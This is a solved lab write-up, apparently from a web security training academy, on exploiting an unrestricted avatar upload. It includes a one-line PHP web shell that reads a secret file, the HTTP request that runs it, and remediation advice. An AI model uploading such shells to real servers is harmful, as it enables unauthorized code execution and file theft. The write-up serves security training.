# Lab 01: Remote Code Execution via Web Shell Upload

**Difficulty:** APPRENTICE  
**Status:** Solved

## Objective

Exploit an unrestricted image upload function to upload a PHP web shell and retrieve the contents of `/home/carlos/secret`.

## Credentials

```text
Username: wiener
Password: peter
```

## Steps

1. Log in using the provided credentials.
2. Navigate to the account page and locate the avatar upload functionality.
3. Upload an arbitrary image and observe its retrieval path in Burp Suite HTTP history:

```http
GET /files/avatars/<YOUR-IMAGE>
```

4. Create a PHP web shell named `exploitt.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

5. Upload `exploitt.php` through the avatar upload functionality.
6. In Burp Repeater, modify the GET request to access the uploaded PHP file:

```http
GET /files/avatars/exploitt.php HTTP/2
Host: <LAB-ID>.web-security-academy.net
```

7. Send the request. The server executes the PHP script and returns the contents of the secret file in the response.
8. Copy the returned secret and submit it using the lab banner's **Submit solution** button.

## Finding

- **Vulnerability:** Unrestricted File Upload
- **Impact:** Remote Code Execution (RCE)
- **Technique:** PHP Web Shell Upload
- **Target File:** `/home/carlos/secret`

## Secret

```text
nCMY8wLik1Irz7WmEPT4FH2skMQzyPlM
```

## Key Takeaways

- Unrestricted file uploads can lead to remote code execution.
- Uploaded files become dangerous when the server executes them.
- Burp Repeater can be used to directly request uploaded files and inspect their execution output.

## Remediation

- Validate file extensions, MIME types, and actual file contents.
- Allow only explicitly permitted file types.
- Store uploads outside the web root.
- Disable script execution in upload directories.
- Generate random filenames and enforce upload restrictions.
